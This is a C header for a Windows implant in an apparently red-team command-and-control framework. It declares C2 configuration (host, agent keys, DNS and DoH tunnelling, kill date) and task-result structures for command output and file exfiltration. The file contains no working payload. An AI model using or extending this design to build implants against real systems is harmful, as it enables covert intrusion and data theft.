#ifndef IMPLANT_H
#define IMPLANT_H

#include <stddef.h>
#include <stdint.h>
#include <windows.h>

#include "wire.h"

/* ---- protocol limits (must match docs/protocol.md) ---- */
#define IMPLANT_MAX_OUTPUT   (1024 * 1024) /* per stdout/stderr stream, bytes */
#define IMPLANT_MAX_FILE     (4 * 1024 * 1024) /* upload/download payload, raw */
#define IMPLANT_MAX_RESPONSE (64 * 1024 * 1024) /* cap on check-in response */
#define IMPLANT_TASK_TIMEOUT 120000 /* kill a running task after this (ms) */
#define IMPLANT_NET_TIMEOUT  30000  /* recv timeout (ms) */
#define IMPLANT_MAX_CMDLINE  32767  /* CreateProcessA's command-line cap */

typedef struct {
    char host[257]; /* full Windows named-pipe path plus NUL */
    int  port;
    /* Baked-in payload build id (HALITE_PAYLOAD_ID). The FIRST check-in sends
     * it instead of an identity and the server answers with the minted
     * agent_id/agent_key, which then ride every later check-in. 0 when the
     * binary was given an explicit agent_id/agent_key on the command line. */
    uint64_t payload_id;
    char agent_id[64];
    char agent_key[128];
    /* DNS transport only (HALITE_DNS_DOMAIN): the zone check-in queries are
     * encoded under. host/port then name the nameserver to query directly
     * (typically port 53). */
    char dns_domain[128];
    /* DoH transport only (HALITE_DOH_URL): the full http(s) URL of the
     * RFC 8484 resolver endpoint check-ins POST to. host/port are still
     * emitted by the builder but unused here; dns_domain names the zone
     * the tunnel queries are encoded under (same as the DNS transport). */
    char doh_url[2048]; /* matches the server's doh_url cap */
    /* Kill date (HALITE_KILL_EPOCH): UTC epoch seconds the implant exits at
     * (wall-clock check at startup and every beacon cycle; no farewell
     * check-in). 0 disables the check. */
    uint64_t kill_epoch;
} implant_config;

/* Outcome of executing one task. Caller frees strings/buffer. */
typedef struct {
    uint64_t task_id;
    uint8_t  status;    /* WIRE_RESULT_DONE / WIRE_RESULT_FAILED */
    int      exit_code; /* -1 when not applicable */
    char     *stdout_str;/* NUL-terminated, may be NULL */
    char     *stderr_str;/* NUL-terminated, may be NULL */
    void     *data;      /* raw bytes, may be NULL (download payload) */
    size_t   data_len;   /* size of the data buffer */
    char     *file_name; /* name for the data payload (a BOF's
                          * CALLBACK_FILE* exfil); may be NULL - the
                          * server then falls back to a generated name */
} task_result;

/* Growable byte buffer used for captured output and file payloads. */
typedef struct strbuf {
    char  *data;
    size_t len;
    size_t cap;
} strbuf;

void sb_init(strbuf *sb);
void sb_free(strbuf *sb);
int  sb_append(strbuf *sb, const void *data, size_t n);
/* Appends printf-formatted text to the buffer (Windows CRT). */
int  sb_appendf(strbuf *sb, const char *fmt, ...);

#endif /* IMPLANT_H */